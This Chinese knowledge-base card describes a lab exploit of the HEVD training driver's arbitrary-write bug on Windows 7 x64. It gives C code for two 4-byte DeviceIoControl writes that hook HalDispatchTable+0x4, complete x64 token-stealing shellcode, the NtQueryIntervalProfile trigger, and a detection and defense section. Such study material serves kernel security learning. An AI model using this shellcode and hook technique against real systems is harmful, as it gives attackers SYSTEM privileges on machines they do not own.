---
id: binary-pwn-kernel-hevd-arbitrary-write-win7-x64-haldispatchtable-shellcode
title: HEVD 任意写 Win7 x64 提权：两次 4 字节写把 HalDispatchTable+0x4 改成 64 位 token 窃取 shellcode 地址，NtQueryIntervalProfile 触发
type: scenario
domain: binary
path: binary/pwn/kernel
technique: hevd-write-what-where-win7-x64-haldispatchtable-shellcode
tags:
- windows
- kernel
- pwn
- hevd
- arbitrary-write
- haldispatchtable
- shellcode
- token-stealing
- ml64
- x64
- lpe
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1287
  verified_at: '2026-12-15T05:26:10+08:00'
  notes: 已对照原文及 6 张图核对：img01/02 VS2019 ShellCode.asm 属性（从生成中排除=否、项类型=自定义生成工具；ml64 /c %(filename).asm，输出 %(filename).obj;%(outputs)）、img03/04 SMEP 幻灯片与 CR4 bit20、img05 SURFACE OBJECT pvScan0→Pixel Data、img06 hManager/hWorker pvScan0 Overwrite 均与原文一致；Win7 x64 token 窃取 shellcode 偏移（gs:[188h]、+210h、ActiveProcessLinks +188h、UniqueProcessId +180h、Token +208h）与原文 asm 一致；Trigger_shellcode 两次 DeviceIoControl 0x22200B 分写低/高 32 位与原文代码一致；GetHalOffset_4 的 DWORD32 截断已在卡内注明 x64 应使用 64 位。原文未在文中给出 Win7 x64 运行结果截图（仅指向外部 GitHub 仓库），PoC 未复跑；Win8.1 段 skip 理由成立（haldispatchtable-kequeryintervalprofile-shellcode-return-restore、gdi-bitmap-palette-pvscan0-arbitrary-rw、windows-smep-bypass-cr4-rop 均 verified 且覆盖同段）。dedup rec=new，top related（what-where-token-steal 为 What/Where 对调任意读 + Win10 直改 Token；kequeryintervalprofile-shellcode-return-restore 为 Win8.1 gadget 链）非同一链。HEVD 训练项目非 CVE，Win7 x64 为实验环境非组件版本（affected_versions 留空正确），无 sources 字段，路径合法。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-hevd-arbitrary-write-win7-x64-haldispatchtable-shellcode/
draft: false
kb_aliases:
- HEVD ArbitraryOverwrite Win7 x64
- Write-What-Where Win7 x64
- HEVD 任意写 x64
- HalDispatchTable+0x4 劫持
- NtQueryIntervalProfile 触发
- ml64 shellcode asm
- 两次 DeviceIoControl 写 8 字节地址
- TriggerArbitraryOverwrite
---

## 一句话结论

HEVD 的 ArbitraryOverwrite（Write-What-Where，IOCTL 0x22200B）在 Win7 x64 上无 SMEP，可直接把它的一次任意写用于劫持 `HalDispatchTable+0x4`：由于该原语每次只写一个 4 字节 ULONG，需要用两次 DeviceIoControl 分别把 64 位 shellcode 地址的低 32 位写到 `where`、高 32 位写到 `where+4`，拼出完整的 8 字节函数指针，再调用 `NtQueryIntervalProfile` 触发跳入内核态 token 窃取 shellcode 提权。

## 原理

- **Win7 x86 的旧思路**（本文基线）：初始化句柄 → 计算 `HalDispatchTable+0x4` 地址 → `TriggerArbitraryOverwrite` 把 shellcode 地址写进 Hook 地址 → `NtQueryIntervalProfile` 触发 → cmd 验证提权。
- **64 位 shellcode（token 窃取，Win7 x64）**：
  - `mov rax, gs:[188h]` 取当前 `_KTHREAD`；
  - `mov rax, [rax+210h]` 取当前 `_EPROCESS`；`mov rcx, rax` 暂存当前进程；`mov rdx, 4`；
  - 循环：`mov rax, [rax+188h]; sub rax, 188h; cmp [rax+180h], rdx; jnz` —— 沿 `ActiveProcessLinks(+0x188)` 找 `UniqueProcessId(+0x180)==4` 的 System 进程；
  - `mov rdx, [rax+0208h]; mov [rcx+0208h], rdx; ret` —— 把 System 进程的 Token(+0x208) 写进当前进程，返回后新开 cmd 即 SYSTEM。
- **4 字节写 → 8 字节地址（x64 关键差异）**：`WRITE_WHAT_WHERE` 驱动每次只做 `*(ULONG*)Where = *(ULONG*)What`，一个指针写不完。原文把 `what` 拆成 `UINT32 lowValue = what; UINT32 highvalue = (what >> 0x20);`，两次 `DeviceIoControl(0x22200B)`：`exploitlow{ What=&what, Where=where }`（写低 4 字节，读 &what 的前 4 字节）与 `exploithigh{ What=&highvalue, Where=where+0x4 }`（写高 4 字节）。
- **Hook 地址计算（GetHalOffset_4）**：`(DWORD32)pNtkrnlpaBase + ((DWORD32)GetProcAddress(LoadLibrary("ntkrnlpa.exe"), "HalDispatchTable") - (DWORD32)hUserSpaceBase) + 0x4` —— 用内核基址加上用户态本地映射里 `HalDispatchTable` 的 RVA 再加 0x4（32 位截断的写法，x64 下应使用 64 位表示；需要内核基址泄露/关闭 KASLR）。
- **64 位 shellcode 的编译嵌入（VS）**：64 位下不能在 C 里内联 32 位 `__asm`，需新建 `ShellCode.asm`（`.code / ShellCode proc ... ret / ShellCode endp / end`），文件属性设“从生成中排除=否、项类型=自定义生成工具”，自定义生成工具命令行 `ml64 /c %(filename).asm`、输出 `%(filename).obj;%(outputs)`；`ShellCode.h` 里 `void ShellCode();` 供 C 引用。
- **触发**：`NtQueryIntervalProfile(0x1337, &interVal)`（ntdll 导出），该调用会走 `HalDispatchTable` 中被改写的函数指针 → 执行 shellcode。
- **边界**：Win8.1 x64 起 SMEP 默认开启，同一 exp 会以 `ATTEMPTED_EXECUTE_OF_NOEXECUTE_MEMORY (0xFC)` 蓝屏（原文的后续章节改用 ROP 关 SMEP + Bitmap 任意读写，见关联卡）。

## 触发条件

- Windows 7 x64（无 SMEP），存在 HEVD 或同型任意写驱动且设备可被用户态打开（`\\.\HackSysExtremeVulnerableDriver`，IOCTL 0x22200B）。
- 已知或可算出 `HalDispatchTable+0x4` 的内核地址（关闭 KASLR 或已泄露 ntoskrnl 基址）。
- 运行在用户态可执行页上的 64 位 shellcode（Win7 x64 无 SMEP，ret2usr 可行）。
- shellcode 的 EPROCESS/KTHREAD 偏移与目标 build 匹配（原文 Win7 x64：+0x210、+0x180、+0x188、+0x208）。

## 利用步骤

1. `CreateFile` 打开 HEVD 设备；`DeviceIoControl` 用 0x22200B。
2. 计算 Hook 地址 `HalDispatchTable+0x4`（内核基址 + 本地映射中该符号 RVA + 4）。
3. 用 ml64 自定义生成工具编译 `ShellCode.asm` 得到 64 位 token 窃取 shellcode，并把其地址（或拷贝到 RWX 页后的地址）作为待写值。
4. `Trigger_shellcode(where, what)`：两次 0x22200B —— 第一次 `What=&what`（低 32 位）、`Where=where`；第二次 `What=&highvalue`（高 32 位）、`Where=where+4`。
5. 调用 `NtQueryIntervalProfile(0x1337, &interVal)` 触发，内核执行 shellcode 替换当前进程 Token。
6. 新开 `cmd`，`whoami` 为 `nt authority\system`。

## PoC

原文核心代码（Win7 x64）：

```c
VOID Trigger_shellcode(UINT64 where, UINT64 what)
{
    WRITE_WHAT_WHERE exploitlow;
    WRITE_WHAT_WHERE exploithigh;
    DWORD lpbReturn = 0;
    UINT32 lowValue = what;
    UINT32 highvalue = (what >> 0x20);

    exploitlow.What  = (PULONG_PTR)& what;
    exploitlow.Where = (PULONG_PTR)where;
    DeviceIoControl(hDevice, 0x22200B, &exploitlow, 0x10, NULL, 0, &lpbReturn, NULL);

    exploithigh.What  = (PULONG_PTR)& highvalue;
    exploithigh.Where = (PULONG_PTR)(where + 0x4);
    DeviceIoControl(hDevice, 0x22200B, &exploithigh, 0x10, NULL, 0, &lpbReturn, NULL);
}
```

```asm
; ShellCode.asm（.code / proc / endp / end），ml64 /c %(filename).asm 汇编
ShellCode proc
    mov     rax, gs:[188h]
    mov     rax, [rax+210h]
    mov     rcx, rax
    mov     rdx, 4
findSystemPid:
    mov    rax, [rax+188h]
    sub    rax, 188h
    cmp    [rax+180h], rdx
    jnz    findSystemPid
    mov    rdx, [rax+0208h]
    mov    [rcx+0208h], rdx
    ret
ShellCode endp
end
```

```c
NtQueryIntervalProfile_t NtQueryIntervalProfile =
    (NtQueryIntervalProfile_t)GetProcAddress(LoadLibraryA("ntdll.dll"), "NtQueryIntervalProfile");
NtQueryIntervalProfile(0x1337, &interVal);   // 触发被劫持的 HalDispatchTable+0x4
```

说明：原文未在卡内复跑；`GetHalOffset_4` 原代码用 `DWORD32` 截断，x64 实际应使用 64 位整数运算。

## 变体与关联

- 同漏洞的另一条利用路（`What/Where` 对调成任意读 + 句柄表找 PID 4 + 直接改写 Token，Win10 19045）：[[binary-pwn-kernel-hevd-arbitrary-write-what-where-token-steal]]。
- Win8.1 x64 起 SMEP 的后续路线（本文下篇/关联）：HalDispatchTable 改钩 `mov cr4,rax; add rsp,28h; ret` gadget（`KiConfigureDynamicProcessor+0x40`）+ 栈平衡返回见 [[binary-pwn-kernel-haldispatchtable-kequeryintervalprofile-shellcode-return-restore]]；一次任意写升级为任意读写的 GDI Bitmap 双对象 pvScan0 手法见 [[binary-pwn-kernel-gdi-bitmap-palette-pvscan0-arbitrary-rw]]；CR4.SMEP 的 ROP 绕过通用卡见 [[binary-pwn-kernel-windows-smep-bypass-cr4-rop]]。
- 同驱动其它漏洞的 Win7 x64 利用：[[binary-pwn-kernel-hevd-win7-x64-stack-overflow-ret2usr-return-restore]]（栈溢出 ret2usr，含 Win7 x64 token 偏移 0x180/0x188/0x208）。
- HalDispatchTable+0x4 + NtQueryIntervalProfile 通用终结技：[[binary-pwn-kernel-cve-2018-8120-setimeinfoex-null-page-lpe]]、[[binary-pwn-kernel-cve-2014-1767-afd-mdl-dangling-double-free-workerfactory-lpe]]。
- 边界：无 KASLR 泄露/开启 SMEP/KVA Shadow 时该直钩路线失效。

## 检测与防御

- 系统/驱动侧：任意写接口必须对 Where/What 做用户指针校验（ProbeForWrite、范围检查）与类型校验；生产禁止加载未签名测试驱动，启用 HVCI/DSE 与易受攻击驱动阻止列表；保持 KASLR/SMEP/HVCI 开启。
- 检测：`HalDispatchTable+0x4` 指向非内核模块地址（普通调用链外）；`NtQueryIntervalProfile` 异常调用；进程高频 `DeviceIoControl(0x22200B)`；EPROCESS.Token 被改为 System 且来源进程非系统；`gs:[0x188]`+0x210/0x180/0x188/0x208 常量序列的 shellcode 特征。
- 防御：Win7 等无 SMEP 系统应尽快退场或限制本地管理员；内核完整性监控（PatchGuard 除外）与驱动签名强制。
